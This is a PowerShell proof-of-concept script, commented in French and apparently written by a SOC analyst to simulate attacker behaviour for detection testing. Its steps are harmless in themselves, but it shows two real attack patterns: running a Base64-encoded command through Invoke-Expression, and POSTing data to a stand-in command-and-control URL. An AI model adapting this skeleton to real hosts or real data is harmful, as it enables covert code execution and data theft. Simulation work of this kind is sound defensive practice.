# ================================
# POC Attaque simulée - SAFE
# Auteur : Hicham (SOC Analyst)
# ================================

Write-Host "[*] Début du POC de simulation..." -ForegroundColor Yellow

$cmd = "Get-ChildItem C:\Windows\System32 | Select-Object -First 5"
$enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd))


Write-Host "[*] Commande encodée en Base64 simulée :" $enc

# --- Exécution simulée d'une commande encodée ---
Write-Host "[*] Exécution simulée..."
Invoke-Expression ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($enc)))

# --- Simulation d'accès à des données sensibles ---
Write-Host "[*] Lecture simulée des processus..." -ForegroundColor Cyan
Get-Process | Select-Object -First 5 | Out-File "$env:TEMP\proc_list.txt"

# --- Simulation d'un exfiltration fictive ---
$fakeC2 = "http://malicious-simulated.test/collect"
Write-Host "[*] Simulation d'envoi de données vers un faux C2 : $fakeC2" -ForegroundColor Red
try {
    $wc = New-Object System.Net.WebClient
    $wc.UploadString($fakeC2, "POST", "DATA=POC-Test-Hicham-$(Get-Date)")
} catch {
    Write-Host "[!] Envoi bloqué ou domaine inexistant (normal)" -ForegroundColor DarkGray
}

# --- Nettoyage ---
Write-Host "[*] Suppression du fichier temporaire..."
Remove-Item "$env:TEMP\proc_list.txt" -ErrorAction SilentlyContinue

Write-Host "[*] POC terminé." -ForegroundColor Green
